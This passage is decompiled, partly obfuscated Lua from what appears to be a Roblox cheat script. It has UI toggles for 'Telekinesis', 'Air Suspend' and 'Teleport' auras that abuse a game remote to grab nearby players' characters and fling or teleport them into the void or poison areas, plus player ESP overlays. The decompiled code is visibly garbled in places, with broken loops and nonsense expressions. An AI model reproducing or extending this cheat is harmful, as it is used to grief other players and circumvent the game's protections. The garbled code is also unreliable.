            while task.wait(.3) do
                if not Active then
                    
                else
                    
                    h = GetPlayerRoot(r26);
                    
                    if not h then
                        
                    end;
                    
                    if TornadoImpact == "Objects" or TornadoImpact == "Player & Object" then
                        d = workspace;
                        v2 = r15;
                        v2 = "pairs";
                        
                        for u, v4 in pairs(d.GetPartBoundsInRadius(d, h.Position, 30)) do
                            v9 = u;
                            r293 = v4;
                            R = B[d];
                            
                            P = R.IsA(R, "BasePart");
                            
                            if P then
                                d = 196;
                                j = not B[d].Anchored and not isPlayerPart(B[d]);
                            end;
                            
                            if P then
                                pcall(function(...)
                                    d = SetNetworkOwner;
                                    R = 9660647313810;
                                    
                                    d.FireServer(d, B[v4], B[v4][r16[r15(";\xa9\x04\xb7\xad\x1e", R)]]);
                                    
                                    return; 
                                end);
                                
                                if not table.find(GrabbedObjects, B[d]) then
                                    table.insert(GrabbedObjects, B[d]);
                                end;
                            end; 
                        end;
                    end;
                    
                    v2 = "Players";
                    
                    if TornadoImpact == v2 or TornadoImpact == "Player & Object" then
                        v2 = r222;
                        v9 = {
                            v2.GetPlayers(v2)
                        };
                        u = v2[3];
                        
                        for u, v9 in v2[1], pairs(k(v9)) do
                            v2 = u;
                            
                            if v9 ~= r26 and v9.Character then
                                if r40(v9) then
                                    
                                else
                                    R = v9.Character;
                                    r294 = R.FindFirstChild(R, "Torso") or R.FindFirstChild(R, "HumanoidRootPart");
                                    
                                    if r294 and (h.Position - r294.Position).Magnitude <= 30 then
                                        pcall(function(...)
                                            d = SetNetworkOwner;
                                            R = 21038830151236;
                                            
                                            d.FireServer(d, r294, r294[r16[r15("\xcc\xf2\x81+\x91\xc2", R)]]);
                                            
                                            return; 
                                        end);
                                        
                                        if not table.find(GrabbedObjects, r294) then
                                            table.insert(GrabbedObjects, r294);
                                        end;
                                    end;
                                end;
                            else
                                
                            end; 
                        end;
                    end;
                end; 
            end;
            
            return; 
        end);
        
        vm154 = AuraTab;
        
        vm154.CreateToggle(vm154, {
            ["Name"] = "Telekinesis Aura    <font face=\"GothamBlack\" color=\"rgb(0,200,255)\">ORBIT</font>   <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>\t <font face=\"GothamBlack\" color=\"rgb(255, 255, 255)\">(PLAYER & OBJECT)</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "TelekinesisAura",
            ["Callback"] = function(arg1_191, ...)
                h = arg1_191;
                Active = h;
                
                if not h then
                    r292();
                end;
                
                return; 
            end
        });
        
        vm154 = AuraTab;
        
        vm154.CreateDropdown(vm154, {
            ["Name"] = "Impact\t  <font face=\"GothamBlack\" color=\"rgb(255,40,0)\">SELECT</font>",
            ["Options"] = {
                "Players",
                "Objects",
                "Player & Object"
            },
            ["CurrentOption"] = {
                "Players"
            },
            ["MultipleOptions"] = false,
            ["Flag"] = "TornadoImpact",
            ["Callback"] = function(arg1_192, ...)
                r292();
                
                TornadoImpact = arg1_192[1];
                
                return; 
            end
        });
        
        vm154 = AuraTab;
        
        vm154.CreateSlider(vm154, {
            ["Name"] = "Distance",
            ["Range"] = {
                1,
                500
            },
            ["Increment"] = 1,
            ["Suffix"] = "Offset",
            ["CurrentValue"] = TornadoOffset,
            ["Flag"] = "AuraDistance",
            ["Callback"] = function(arg1_193, ...)
                TornadoOffset = arg1_193;
                
                return; 
            end
        });
        
        vm154 = AuraTab;
        
        vm154.CreateSlider(vm154, {
            ["Name"] = "Height",
            ["Range"] = {
                1,
                500
            },
            ["Increment"] = 1,
            ["Suffix"] = "Height",
            ["CurrentValue"] = TornadoHeight,
            ["Flag"] = "AuraHeight",
            ["Callback"] = function(arg1_194, ...)
                TornadoHeight = arg1_194;
                
                return; 
            end
        });
        
        vm154 = AuraTab;
        
        vm154.CreateSlider(vm154, {
            ["Name"] = "Rotation Speed",
            ["Range"] = {
                .01,
                1
            },
            ["Increment"] = .001,
            ["Suffix"] = "Speed",
            ["CurrentValue"] = TornadoSpeed,
            ["Flag"] = "AuraSpeed",
            ["Callback"] = function(arg1_195, ...)
                TornadoSpeed = arg1_195;
                
                return; 
            end
        });
        
        vm154 = AuraTab;
        
        vm154.CreateSection(vm154, "Air Aura");
        
        r295 = 50;
        r296 = {};
        r298 = "Players";
        CONFIG = {
            ["AURA_RADIUS"] = 30,
            ["SCAN_DELAY"] = .1,
            ["MAX_DISTANCE"] = 30
        };
        isPlayerPart = function(arg1_196, ...)
            h = arg1_196;
            u = r222;
            e = u[2];
            u = u[1];
            
            for v1, v9 in ipairs(u.GetPlayers(u)) do
                v2 = v1;
                
                if v9.Character and h.IsDescendantOf(h, v9.Character) then
                    return true;
                else
                    
                end; 
            end;
            
            return false; 
        end;
        cleanUpObjects = function(...)
            v1 = r296;
            h = 143[2];
            v1 = 143[1];
            
            for e, v2 in pairs(v1) do
                u = e;
                
                if v2 then
                    v9 = v2.Parent;
                end;
                
                if v2 then
                    v2.Destroy(v2);
                end; 
            end;
            
            r296 = {};
            
            return; 
        end;
        vm161 = AuraTab;
        
        vm161.CreateToggle(vm161, {
            ["Name"] = "Air Suspend Aura   <font face=\"GothamBlack\" color=\"rgb(120,0,255)\">FLY</font>    <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>\t <font face=\"GothamBlack\" color=\"rgb(255, 255, 255)\">(PLAYER & OBJECT)</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AirSuspendAura",
            ["Callback"] = function(arg1_197, ...)
                if arg1_197 then
                    task.spawn(function(...)
                        e = r16;
                        
                        while task.wait(.3) do
                            if not r297 then
                                break;
                            else
                                v1 = r26.Character;
                                h = v1 and v1.FindFirstChild(v1, "HumanoidRootPart");
                                
                                if not h then
                                    
                                end;
                                
                                d = workspace;
                                P = "\xa8-\xbf\x8b\xad(W\x18\xfb\xb9\x88";
                                v2 = CONFIG;
                                
                                R = r15(P, 18983530242695);
                                u = v2[3];
                                v2 = v2[1];
                                
                                for u, v4 in v2, pairs(d.GetPartBoundsInRadius(d, h.Position, v2[r16[R]])) do
                                    v9 = u;
                                    r299 = v4;
                                    R = B[d];
                                    
                                    P = R.IsA(R, "BasePart");
                                    
                                    if P then
                                        d = 212;
                                        j = not B[d].Anchored and not isPlayerPart(B[d]);
                                    end;
                                    
                                    if P then
                                        if r298 == "Objects" or r298 == "Player & Object" then
                                            pcall(function(...)
                                                d = SetNetworkOwner;
                                                R = 1117284450824;
                                                
                                                d.FireServer(d, B[v4], B[v4][r16[r15("\xc3$\xaa\x08\x9d\xe2", R)]]);
                                                
                                                return; 
                                            end);
                                        end;
                                    end; 
                                end;
                                
                                v9 = "Players";
                                
                                if r298 == v9 or r298 == "Player & Object" then
                                    v9 = r222;
                                    v4 = {
                                        v9.GetPlayers(v9)
                                    };
                                    v1 = v9[1];
                                    u = v9[2];
                                    
                                    for v2, v4 in pairs(k(v4)) do
                                        R = v4 ~= r26;
                                        v9 = v2;
                                        
                                        if R then
                                            j = v4.Character;
                                        end;
                                        
                                        if R then
                                            if r40(v4) then
                                                
                                            else
                                                P = v4.Character;
                                                r300 = P.FindFirstChild(P, "Torso") or P.FindFirstChild(P, "HumanoidRootPart");
                                                
                                                if r300 and (h.Position - r300.Position).Magnitude <= CONFIG.MAX_DISTANCE then
                                                    pcall(function(...)
                                                        d = SetNetworkOwner;
                                                        
                                                        d.FireServer(d, r300, r300.CFrame);
                                                        
                                                        return; 
                                                    end);
                                                end;
                                            end;
                                        else
                                            
                                        end; 
                                    end;
                                end;
                            end; 
                        end;
                        
                        return; 
                    end);
                    r297 = coroutine.create(function(...)
                        e = r16;
                        
                        while task.wait(CONFIG.SCAN_DELAY) do
                            h = r26.Character;
                            
                            if not (h and h.FindFirstChild(h, "HumanoidRootPart")) then
                                return;
                            else
                                d = workspace;
                                v2 = "AURA_RADIUS";
                                v1 = v2[2];
                                v2 = "pairs";
                                
                                for u, v4 in pairs(d.GetPartBoundsInRadius(d, h.Position, CONFIG[v2])) do
                                    v9 = u;
                                    
                                    if v4.IsA(v4, "BasePart") and (not v4.Anchored and not isPlayerPart(v4)) then
                                        if r298 == "Objects" or r298 == "Player & Object" then
                                            if not r296[v4] then
                                                
                                                j = Instance.new("BodyVelocity");
                                                
                                                j.Name = "AirSuspendBV";
                                                j.MaxForce = Vector3.new(math.huge, math.huge, math.huge);
                                                j.Velocity = Vector3.new(0, r295, 0);
                                                j.Parent = v4;
                                                
                                                r296[v4] = j;
                                            end;
                                        end;
                                    end; 
                                end;
                                
                                v9 = "Players";
                                
                                if r298 == v9 or r298 == "Player & Object" then
                                    v9 = r222;
                                    v4 = {
                                        v9.GetPlayers(v9)
                                    };
                                    v2 = v9[3];
                                    
                                    for v2, v4 in v9[1], pairs(k(v4)) do
                                        R = v4 ~= r26;
                                        v9 = v2;
                                        
                                        if R then
                                            j = v4.Character;
                                        end;
                                        
                                        if R then
                                            if r40(v4) then
                                                
                                            else
                                                P = v4.Character;
                                                j = P.FindFirstChild(P, "Torso") or P.FindFirstChild(P, "HumanoidRootPart");
                                                
                                                if j then
                                                    R = (h.Position - j.Position).Magnitude <= CONFIG.MAX_DISTANCE;
                                                end;
                                                
                                                if j then
                                                    if not r296[v4] then
                                                        
                                                        R = Instance.new("BodyVelocity");
                                                        
                                                        R.Name = "AirSuspendBV";
                                                        R.MaxForce = Vector3.new(math.huge, math.huge, math.huge);
                                                        R.Velocity = Vector3.new(0, r295, 0);
                                                        
                                                        P = j;
                                                        
                                                        R.Parent = P;
                                                        
                                                        r296[v4] = R;
                                                    end;
                                                end;
                                            end;
                                        else
                                            
                                        end; 
                                    end;
                                end;
                            end; 
                        end;
                        
                        return; 
                    end);
                    
                    coroutine.resume(r297);
                else
                    if r297 then
                        coroutine.close(r297);
                    end;
                    
                    cleanUpObjects();
                    
                    return;
                end; 
            end
        });
        
        vm161 = AuraTab;
        dropdown = vm161.CreateDropdown(vm161, {
            ["Name"] = "Impact\t  <font face=\"GothamBlack\" color=\"rgb(255,40,0)\">SELECT</font>",
            ["Options"] = {
                "Players",
                "Objects",
                "Player & Object"
            },
            ["CurrentOption"] = {
                "Players"
            },
            ["MultipleOptions"] = false,
            ["Flag"] = "AirSuspendImpact",
            ["Callback"] = function(arg1_198, ...)
                cleanUpObjects();
                
                r298 = arg1_198[1];
                
                return; 
            end
        });
        vm161 = AuraTab;
        
        vm161.CreateInput(vm161, {
            ["Name"] = "Speed",
            ["CurrentValue"] = tostring(r295),
            ["PlaceholderText"] = "Enter speed",
            ["RemoveTextAfterFocusLost"] = false,
            ["Flag"] = "AirSuspendSpeed",
            ["Callback"] = function(arg1_199, ...)
                d = tonumber;
                
                e = d(arg1_199);
                
                if e then
                    d = g;
                    r295 = d;
                end;
                
                return; 
            end
        });
        
        vm161 = AuraTab;
        
        vm161.CreateSection(vm161, "Teleport");
        
        r301 = false;
        r302 = "Cursed Cloud";
        vm17 = AuraTab;
        
        vm17.CreateToggle(vm17, {
            ["Name"] = "Teleport Aura\t  <font face=\"GothamBlack\" color=\"rgb(0,255,128)\">TP</font>    <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>\t<font face=\"GothamBlack\" color=\"rgb(255, 255, 255)\">(PLAYER)</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "TeleportAura",
            ["Callback"] = function(arg1_200, ...)
                h = arg1_200;
                r301 = h;
                
                if h then
                    g = r303;
                    
                    if g then
                        g = r303;
                        
                        g.Disconnect(g);
                    end;
                    
                    g = r25.Heartbeat;
                    
                    r303 = g.Connect(g, function(...)
                        v1 = "Character";
                        h = r26[v1];
                        g = h;
                        h = g and h.FindFirstChild(h, "HumanoidRootPart");
                        
                        if not h then
                            return;
                        end;
                        
                        u = r222;
                        e = u[2];
                        u = u[1];
                        
                        for v1, v9 in pairs(u.GetPlayers(u)) do
                            v2 = v1;
                            
                            if v9 ~= r26 and v9.Character then
                                d = r40;
                                
                                if d(v9) then
                                    
                                else
                                    d = v9.Character;
                                    
                                    r304 = d.FindFirstChild(d, "HumanoidRootPart");
                                    
                                    if r304 and (h.Position - r304.Position).Magnitude <= 30 then
                                        pcall(function(...)
                                            d = SetNetworkOwner;
                                            v1 = r304;
                                            R = 16799779577487;
                                            
                                            d.FireServer(d, r304, v1[r16[r15("\xcd\xaa\x0f\t\xfa\xb4", R)]]);
                                            
                                            return; 
                                        end);
                                        
                                        Vector3.new(0, 0, 0);
                                        
                                        if r302 == "Cursed Cloud" then
                                            Vector3.new(900000, 100, 3000);
                                        else
                                            if r302 == "Spawn" then
                                                Vector3.new(0, 0, 0);
                                            else
                                                if r302 == "Void" then
                                                    Vector3.new(0, 1000000000000, 0);
                                                else
                                                    if r302 == "Cozy Place" then
                                                        Vector3.new(592, 153, -101);
                                                    else
                                                        if r302 == "Big Cave" then
                                                            Vector3.new(-97.15, -7.35, 549.19);
                                                        else
                                                            if r302 == "Small Cave" then
                                                                Vector3.new(-35.08, -7.35, -275.37);
                                                            else
                                                                if r302 == "Small Cave 2" then
                                                                    Vector3.new(137.87, -7.35, -389.94);
                                                                else
                                                                    if r302 == "Very Very Small Cave" then
                                                                        Vector3.new(191.09, -7.35, -564.27);
                                                                    else
                                                                        if r302 == "Island Cave" then
                                                                            Vector3.new(90.77, 282.19, 333.66);
                                                                        else
                                                                            if r302 == "Poison" then
                                                                                Vector3.new(71.25, -68.07, 269.03);
                                                                            end;
                                                                            
                                                                            r304.CFrame = CFrame.new(Vector3.new(0, 0, 0));
                                                                        end;
                                                                    end;
                                                                end;
                                                            end;
                                                        end;
                                                    end;
                                                end;
                                            end;
                                        end;
                                    end;
                                end;
                            else
                                
                            end; 
                        end;
                        
                        return; 
                    end);
                else
                    if r303 then
                        g = r303;
                        
                        g.Disconnect(g);
                    end;
                    
                    return;
                end; 
            end
        });
        
        vm17 = AuraTab;
        
        vm17.CreateDropdown(vm17, {
            ["Name"] = "Teleport Location",
            ["Options"] = {
                "Cursed Cloud",
                "Spawn",
                "Void",
                "Cozy Place",
                "Big Cave",
                "Small Cave",
                "Small Cave 2",
                "Very Very Small Cave",
                "Island Cave",
                "Poison"
            },
            ["CurrentOption"] = {
                "Cursed Cloud"
            },
            ["Flag"] = "TeleportAuraLocation",
            ["Callback"] = function(arg1_201, ...)
                r302 = arg1_201[1];
                
                return; 
            end
        });
        
        vm17 = VisualTab;
        
        vm17.CreateLabel(vm17, "Shaders", "cloudy");
        
        Lighting = game.Lighting;
        InnerUFO = Workspace.Map.AlwaysHereTweenedObjects.InnerUFO.Object.ObjectModel;
        OuterUFO = Workspace.Map.AlwaysHereTweenedObjects.OuterUFO.Object.ObjectModel;
        DefaultLighting = {
            ["ClockTime"] = Lighting.ClockTime,
            ["Brightness"] = Lighting.Brightness,
            ["OutdoorAmbient"] = Lighting.OutdoorAmbient,
            ["EnvironmentDiffuseScale"] = Lighting.EnvironmentDiffuseScale,
            ["EnvironmentSpecularScale"] = Lighting.EnvironmentSpecularScale,
            ["ExposureCompensation"] = Lighting.ExposureCompensation,
            ["FogColor"] = Lighting.FogColor,
            ["FogEnd"] = Lighting.FogEnd,
            ["FogStart"] = Lighting.FogStart,
            ["MoonAngularSize"] = Lighting.Sky.MoonAngularSize,
            ["StarCount"] = Lighting.Sky.StarCount
        };
        States = {
            ["BeamLights"] = false,
            ["DayNight"] = false,
            ["Textures"] = false
        };
        vm46 = VisualTab;
        
        vm46.CreateToggle(vm46, {
            ["Name"] = "Beam Lights\t  <font face=\"GothamBlack\" color=\"rgb(0,255,0)\">NEON</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "BeamLights",
            ["Callback"] = function(arg1_202, ...)
                h = arg1_202;
                v2 = "c-V\x8e\x90\xdb\xc1\x7f\xeb\xdd";
                d = States;
                
                d[r16[r15(v2, 9520941519185)]] = h;
                
                if h then
                    v2 = "Brightness";
                    v1 = v2[3];
                    u = v2[1];
                    
                    for v1, v9 in u, pairs(u) do
                        OuterUFO.Laser.Beam[v1] = v9;
                        InnerUFO.Laser.Beam[v1] = v9; 
                    end;
                    
                    v2 = "new";
                    
                    ColorSequenceKeypoint.new(0, Color3.fromRGB(0, 255, 0));
                    ColorSequenceKeypoint.new(0.5, Color3.fromRGB(0, 75, 0));
                    ColorSequenceKeypoint.new(.9, Color3.fromRGB(84, 230, 96));
                    
                    P = {
                        ColorSequenceKeypoint.new(1, Color3.fromRGB(193, 230, 187))
                    };
                    
                    OuterUFO.Laser.Beam.Color = ColorSequence[v2](v2);
                    OuterUFO.Laser.Beam.Width0 = 2;
                    OuterUFO.Laser.Beam.Width1 = 10;
                    InnerUFO.Laser.Beam.Color = OuterUFO.Laser.Beam.Color;
                    
                    v4 = r15("*\xd9:\xe6\xb6\x91", 14073102784921);
                    
                    InnerUFO.Laser.Beam.Width0 = 2;
                    
                    InnerUFO.Laser.Beam[r16[v4]] = 13;
                    
                    d = Workspace;
                    v2 = d.GetDescendants;
                    u = v2[3];
                    
                    for u, v9 in v2[1], v2(d), v2[1], v4 do
                        v2 = u;
                        
                        if v9.Name == "GrabParts" then
                            
                            d = v9.WaitForChild(v9, "BeamPart");
                            v4 = d.WaitForChild(d, "GrabBeam");
                            
                            v4.Brightness = 10;
                            v4.LightEmission = 1;
                            v4.LightInfluence = 0;
                        end; 
                    end;
                    
                    d = Workspace;
                    v2 = d.GetDescendants;
                    v1 = v2[2];
                    u = v2[3];
                    
                    for u, v9 in v2(d) do
                        v2 = u;
                        
                        if v9.Name == "Campfire" then
                            
                            d = v9.WaitForChild(v9, "FirePlayerPart");
                            v4 = d.WaitForChild(d, "FireLight");
                            
                            v4.Brightness = 5;
                            v4.Shadows = false;
                        else
                            if v9.Name == "FireworkSparkler" then
                                
                                d = v9.WaitForChild(v9, "Stick");
                                v4 = d.WaitForChild(d, "Attachment");
                                v4 = v4.WaitForChild(v4, "PointLight");
                                
                                v4.Brightness = 5;
                                v4.Range = 15;
                                v4.Shadows = true;
                            end;
                        end; 
                    end;
                else
                    OuterUFO.Laser.Beam.Brightness = 1;
                    InnerUFO.Laser.Beam.Brightness = 1;
                end;
                
                return; 
            end
        });
        
        vm46 = VisualTab;
        
        vm46.CreateToggle(vm46, {
            ["Name"] = "Day/Night Mode\t <font face=\"GothamBlack\" color=\"rgb(0,0,120)\">ATMOSPHERE</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "DayNight",
            ["Callback"] = function(arg1_203, ...)
                h = arg1_203;
                
                States.DayNight = h;
                
                if h then
                    Lighting.ClockTime = 4;
                    Lighting.Brightness = 3;
                    
                    Lighting.OutdoorAmbient = Color3.fromRGB(0, 0, 0);
                    Lighting.EnvironmentDiffuseScale = 0;
                    Lighting.EnvironmentSpecularScale = 1;
                    Lighting.ExposureCompensation = -1;
                    Lighting.Sky.MoonAngularSize = 20;
                    Lighting.Sky.StarCount = 5000;
                    Lighting.FogColor = Color3.fromRGB(52, 52, 52);
                    Lighting.FogEnd = 1000;
                    Lighting.FogStart = 0;
                else
                    Lighting.ClockTime = DefaultLighting.ClockTime;
                    Lighting.Brightness = DefaultLighting.Brightness;
                    Lighting.OutdoorAmbient = DefaultLighting.OutdoorAmbient;
                    Lighting.EnvironmentDiffuseScale = DefaultLighting.EnvironmentDiffuseScale;
                    Lighting.EnvironmentSpecularScale = DefaultLighting.EnvironmentSpecularScale;
                    Lighting.ExposureCompensation = DefaultLighting.ExposureCompensation;
                    Lighting.Sky.MoonAngularSize = DefaultLighting.MoonAngularSize;
                    Lighting.Sky.StarCount = DefaultLighting.StarCount;
                    Lighting.FogColor = DefaultLighting.FogColor;
                    Lighting.FogEnd = DefaultLighting.FogEnd;
                    Lighting.FogStart = DefaultLighting.FogStart;
                end;
                
                return; 
            end
        });
        
        vm46 = VisualTab;
        
        vm46.CreateToggle(vm46, {
            ["Name"] = "Better Textures & Materials   <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">OPTIMIZATION</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "Textures",
            ["Callback"] = function(arg1_204, ...)
                h = arg1_204;
                d = States;
                
                d.Textures = h;
                
                if h then
                    OuterUFO.Laser.Beam.Texture = "rbxassetid://8933355899";
                    InnerUFO.Laser.Beam.Texture = "rbxassetid://8933355899";
                    
                    d = Workspace;
                    u = d.GetDescendants;
                    e = u[2];
                    
                    for v1, v9 in ("Workspace")(d) do
                        v2 = v1;
                        
                        if v9.Name == "Button" then
                            v9.Material = Enum.Material.Neon;
                            
                            if v9.Parent.Name == "BombMissile" then
                                
                                v9.BrickColor = BrickColor.new(210, 0, 0);
                            end;
                        end; 
                    end;
                else
                    OuterUFO.Laser.Beam.Texture = "";
                    InnerUFO.Laser.Beam.Texture = "";
                end;
                
                return; 
            end
        });
        
        Lighting.GlobalShadows = true;
        Lighting.Technology = Enum.Technology.Future;
        Lighting.GeographicLatitude = 20;
        
        vm46 = Workspace.DescendantAdded;
        
        vm46.Connect(vm46, function(arg1_205, ...)
            h = arg1_205;
            
            if States.BeamLights then
                if h.Name == "Campfire" then
                    
                    d = h.WaitForChild(h, "FirePlayerPart");
                    e = d.WaitForChild(d, "FireLight");
                    
                    e.Brightness = 5;
                    e.Shadows = false;
                else
                    if h.Name == "FireworkSparkler" then
                        
                        d = h.WaitForChild(h, "Stick");
                        g = d.WaitForChild(d, "Attachment");
                        e = g.WaitForChild(g, "PointLight");
                        
                        e.Brightness = 5;
                        e.Range = 15;
                        e.Shadows = true;
                    else
                        if h.Name == "GrabParts" then
                            
                            d = h.WaitForChild(h, "BeamPart");
                            e = d.WaitForChild(d, "GrabBeam");
                            
                            e.Brightness = 10;
                            e.LightEmission = 1;
                            e.LightInfluence = 0;
                        end;
                    end;
                end;
            end;
            
            if States.Textures and h.Name == "Button" then
                h.Material = Enum.Material.Neon;
                
                if h.Parent.Name == "BombMissile" then
                    
                    h.BrickColor = BrickColor.new(210, 0, 0);
                end;
            end;
            
            return; 
        end);
        
        vm46 = VisualTab;
        
        vm46.CreateLabel(vm46, "Player ESP", "user");
        
        vm46 = _G;
        vm185 = d;
        vm114 = "PlayerHighlightColor";
        vm179 = _G.PlayerHighlightColor;
        vm82 = vm179;
        
        if vm179 then
            _G.PlayerHighlightColor = vm179;
            
            d = d;
            vm46 = _G;
            vm114 = "ObjectHighlightColor";
            vm185 = d;
            vm179 = _G.ObjectHighlightColor;
            vm82 = vm179;
            
            if vm179 then
                _G.ObjectHighlightColor = vm179;
                
                d = d;
                r305 = {
                    ["ph"] = false,
                    ["pi"] = false,
                    ["oh"] = false,
                    ["own"] = false,
                    ["conns"] = {}
                };
                r306 = {};
                r307 = {};
                r308 = {};
                discAll = function(...)
                     
                end;
                rmHighlight = function(arg1_206, ...)
                    h = arg1_206;
                    
                    if r306[h] then
                        d = r306[h];
                        
                        d.Destroy(d);
                        
                        r306[h] = nil;
                    end;
                    
                    return; 
                end;
                rmIcon = function(arg1_207, ...)
                    h = arg1_207;
                    
                    if r307[h] then
                        d = r307[h];
                        
                        d.Destroy(d);
                        
                        r307[h] = nil;
                    end;
                    
                    return; 
                end;
                mkHighlight = function(arg1_208, arg2_208, ...)
                    e = arg2_208;
                    
                    rmHighlight(e);
                    
                    v1 = Instance.new("Highlight");
                    
                    v1.FillColor = _G.PlayerHighlightColor;
                    v1.OutlineColor = Color3.new(0, 0, 0);
                    v1.FillTransparency = 0;
                    v1.OutlineTransparency = 0;
                    v1.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop;
                    v1.Adornee = arg1_208;
                    
                    g = game;
                    v1.Parent = g.GetService(g, "CoreGui");
                    
                    r306[e] = v1;
                    
                    return; 
                end;
                mkIcon = function(arg1_209, arg2_209, ...)
                    h = arg1_209;
                    e = arg2_209;
                    
                    if not h then
                        return;
                    end;
                    
                    v1 = h.FindFirstChild(h, "HumanoidRootPart");
                    
                    if not v1 then
                        return;
                    end;
                    
                    rmIcon(e);
                    
                    u = Instance.new("BillboardGui");
                    
                    u.Adornee = v1;
                    u.Size = UDim2.new(0, 100, 0, 100);
                    u.AlwaysOnTop = true;
                    u.StudsOffset = Vector3.new(0, 3, 0);
                    v2 = Instance.new("ImageLabel");
                    
                    v2.BackgroundTransparency = 1;
                    v2.Size = UDim2.new(0, 64, 0, 64);
                    v2.Position = UDim2.new(0.5, -32, 0, 0);
                    v2.Image = "https://www.roblox.com/headshot-thumbnail/image?userId=" .. e.UserId .. "&width=420&height=420&format=png";
                    v2.Parent = u;
                    v9 = Instance.new("TextLabel");
                    
                    v9.BackgroundTransparency = 1;
                    v9.Size = UDim2.new(1, 0, 0, 20);
                    v9.Position = UDim2.new(0, 0, 1, -20);
                    v9.Text = e.DisplayName .. " (@" .. e.Name .. ")";
                    v9.TextColor3 = Color3.new(1, 1, 1);
                    v9.TextStrokeTransparency = 0;
                    v9.Font = Enum.Font.GothamBold;
                    v9.TextScaled = true;
                    v9.Parent = u;
                    
                    g = game;
                    u.Parent = g.GetService(g, "CoreGui");
                    
                    r307[e] = u;
                    
                    return; 
                end;
                attachPlayer = function(arg1_210, ...)
                    r309 = arg1_210;
                    v1 = r309.CharacterAdded;
                    
                    table.insert(r305.conns, v1.Connect(v1, function(arg1_211, ...)
                        h = arg1_211;
                        
                        v2 = r15("\x15\x97\xc2\xf2", 13611702786242);
                        
                        task[r16[v2]](.2);
                        
                        e = r305.ph;
                        g = r305.pi;
                        
                        if e then
                            g = arg1_211;
                        end;
                        
                        if g then
                            mkHighlight(h, r309);
                        end;
                        
                        e = r305.pi;
                        g = 392;
                        
                        if e then
                            g = arg1_211;
                        end;
                        
                        if g then
                            mkIcon(h, r309);
                        end;
                        
                        d = h.WaitForChild(h, "Humanoid").Died;
                        
                        r310 = d.Connect(d, function(...)
                            rmHighlight(r309);
                            
                            rmIcon(r309);
                            
                            d = r310;
                            
                            if d then
                                d = r310;
                                
                                d.Disconnect(d);
                            end;
                            
                            return; 
                        end);
                        
                        table.insert(r305.conns, r310);
                        
                        return; 
                    end));
                    
                    return; 
                end;
                
                discAll();
                
                vm187 = r222;
                vm187 = {
                    ipairs(vm187.GetPlayers(vm187))
                };
                
                vm172, vm187 = ipairs(vm187.GetPlayers(vm187))(vm187[2], vm187[3]);
                
                while vm172 do
                    
                    vm185 = vm188(vm186, vm187[3]);
                    
                    if vm187 ~= r26 then
                        attachPlayer(vm187);
                    end; 
                end;
                
                vm190 = "BombMissile";
                vm172 = r222.PlayerAdded;
                
                table.insert(r305.conns, vm172.Connect(vm172, attachPlayer));
                
                vm172 = r222.PlayerRemoving;
                
                table.insert(r305.conns, vm172.Connect(vm172, function(arg1_212, ...)
                    h = arg1_212;
                    
                    rmHighlight(h);
                    
                    rmIcon(h);
                    
                    return; 
                end));
                
                vm185 = VisualTab;
                
                vm185.CreateToggle(vm185, {
                    ["Name"] = "Player ESP    <font face=\"GothamBlack\" color=\"rgb(0,255,29)\">HIGHLIGHT</font>",
                    ["CurrentValue"] = false,
                    ["Callback"] = function(arg1_213, ...)
                        h = arg1_213;
                        e = arg1_213;
                        
                        r305.ph = e;
                        
                        u = r222;
                        u = "ipairs";
                        
                        for v1, v9 in ipairs(u.GetPlayers(u)) do
                            v2 = v1;
                            
                            if v9 ~= r26 then
                                v4 = v9.Character;
                                
                                if h then
                                    j = d;
                                end;
                                
                                if h then
                                    mkHighlight(v4, v9);
                                else
                                    rmHighlight(v9);
                                end;
                            end; 
                        end;
                        
                        return; 
                    end
                });
                
                vm185 = VisualTab;
                
                vm185.CreateToggle(vm185, {
                    ["Name"] = "Player ESP    <font face=\"GothamBlack\" color=\"rgb(255,255,0)\">ICON</font>",
                    ["CurrentValue"] = false,
                    ["Callback"] = function(arg1_214, ...)
                        h = arg1_214;
                        e = arg1_214;
                        
                        r305.pi = e;
                        
                        u = r222;
                        u = "ipairs";
                        
                        for v1, v9 in ipairs(u.GetPlayers(u)) do
                            v2 = v1;
                            
                            if v9 ~= r26 then
                                v4 = v9.Character;
                                
                                if h then
                                    j = d;
                                end;
                                
                                if h then
                                    mkIcon(v4, v9);
                                else
                                    rmIcon(v9);
                                end;
                            end; 
                        end;
                        
                        return; 
                    end
                });
                
                vm185 = VisualTab;
                
                vm185.CreateLabel(vm185, "Object ESP", "box");
                
                isToysFolder = function(arg1_215, ...)
                    h = arg1_215;
                    
                    e = h.IsA(h, "Folder");
                    
                    if e then
                        e = h.Name;
                        
                        g = e.match(e, "SpawnedInToys$");
                    end;
                    
                    return e; 
                end;
                clearMissingOH = function(...)
                    v1 = r308;
                    e = 143[3];
                    v1 = 143[1];
                    
                    for e, v2 in v1, pairs(v1) do
                        if not e or not e.Parent then
                            if v2 then
                                v2.Destroy(v2);
                            end;
                            
                            r308[e] = nil;
                        end; 
                    end;
                    
                    return; 
                end;
                addObjHighlight = function(arg1_216, ...)
                    h = arg1_216;
                    
                    if r308[h] then
                        return;
                    end;
                    
                    e = Instance.new("Highlight");
                    
                    e.FillColor = _G.ObjectHighlightColor;
                    e.OutlineColor = Color3.new(0, 0, 0);
                    e.FillTransparency = 0;
                    e.OutlineTransparency = 0;
                    e.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop;
                    e.Adornee = h;
                    
                    g = game;
                    e.Parent = g.GetService(g, "CoreGui");
                    
                    r308[h] = e;
                    
                    return; 
                end;
                refreshObjects = function(...)
                    clearMissingOH();
                    
                    v1 = workspace;
                    v1 = "ipairs";
                    
                    for e, v2 in ipairs(v1.GetChildren(v1)) do
                        u = e;
                        
                        if isToysFolder(v2) then
                            P = v2.GetDescendants;
                            j = P[3];
                            
                            for j, P in P[1], ipairs(P(v2)) do
                                
                                X = P.IsA(P, "Model");
                                R = j;
                                
                                if X then
                                    H = P.PrimaryPart or P.FindFirstChildWhichIsA(P, "BasePart");
                                    d = ipairs;
                                end;
                                
                                if X then
                                    if r305.oh then
                                        addObjHighlight(P);
                                    else
